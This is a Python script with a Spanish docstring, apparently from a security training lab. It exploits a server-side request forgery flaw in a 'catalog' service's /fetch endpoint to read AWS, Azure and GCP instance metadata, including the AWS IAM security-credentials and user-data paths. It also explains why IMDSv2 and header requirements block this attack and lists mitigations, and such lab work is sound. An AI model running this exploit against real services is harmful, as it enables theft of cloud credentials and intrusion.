"""Explotación del SSRF de catalog para leer el servicio de metadata (IMDS).

El endpoint /fetch de catalog (modo vulnerable) hace peticiones a cualquier
URL. En la nube, esto permite alcanzar el servicio de metadata de la VM:

- AWS IMDSv1:  http://169.254.169.254/latest/meta-data/  (GET simple, sin headers)
- Azure IMDS:  http://169.254.169.254/metadata/instance  (exige header Metadata:true)
- GCP:         http://metadata.google.internal/computeMetadata/v1/  (exige header Metadata-Flavor)

Nota clave del lab: AWS IMDSv2 exige obtener un token con PUT, así que un SSRF
que solo puede hacer GET queda bloqueado. Azure y GCP exigen headers especiales
que este SSRF simple no puede añadir. Por eso endurecer IMDS mitiga SSRF.

Uso:
  python ssrf_metadata.py                                # contra catalog dentro de la red docker
  python ssrf_metadata.py --catalog http://localhost:8003
"""
import argparse
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

TARGETS = {
    "aws-imdsv1-root": "http://169.254.169.254/latest/meta-data/",
    "aws-imdsv1-iam": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "aws-imdsv1-userdata": "http://169.254.169.254/latest/user-data/",
    "azure-instance": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "gcp-instance": "http://metadata.google.internal/computeMetadata/v1/instance/",
    "local-selftest": "http://frontend/healthz-no-existe",  # prueba de conectividad interna
}


def fetch_via_catalog(catalog: str, target: str) -> tuple[int, str]:
    url = f"{catalog}/fetch?url={urllib.parse.quote(target, safe='')}"
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.status, resp.read().decode(errors="replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode(errors="replace")[:300]
    except urllib.error.URLError as exc:
        return -1, str(exc)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--catalog", default="http://catalog:8003", help="URL base del servicio catalog")
    parser.add_argument("--target", choices=list(TARGETS), help="probar un solo objetivo")
    args = parser.parse_args()

    targets = {args.target: TARGETS[args.target]} if args.target else TARGETS
    print(f"[*] Explotando SSRF en {args.catalog}/fetch\n")

    for name, target in targets.items():
        status, body = fetch_via_catalog(args.catalog, target)
        print(f"--- {name} ---")
        print(f"    GET {target}")
        print(f"    HTTP {status}")
        if status == 200:
            try:
                parsed = json.loads(body)
                inner = parsed.get("body", body)
            except json.JSONDecodeError:
                inner = body
            preview = str(inner)[:500]
            print(f"    RESPUESTA (recorte):\n{textwrap_indent(preview)}")
        else:
            print(f"    {body[:200]}")
        print()

    print("[*] Si AWS IMDSv1 respondió, cualquier SSRF GET roba credenciales IAM temporales.")
    print("[*] Mitigación: IMDSv2 (token por PUT), allowlist de salida y bloqueo de 169.254.0.0/16.")
    return 0


def textwrap_indent(text: str) -> str:
    return "\n".join("        " + line for line in text.splitlines())


if __name__ == "__main__":
    sys.exit(main())
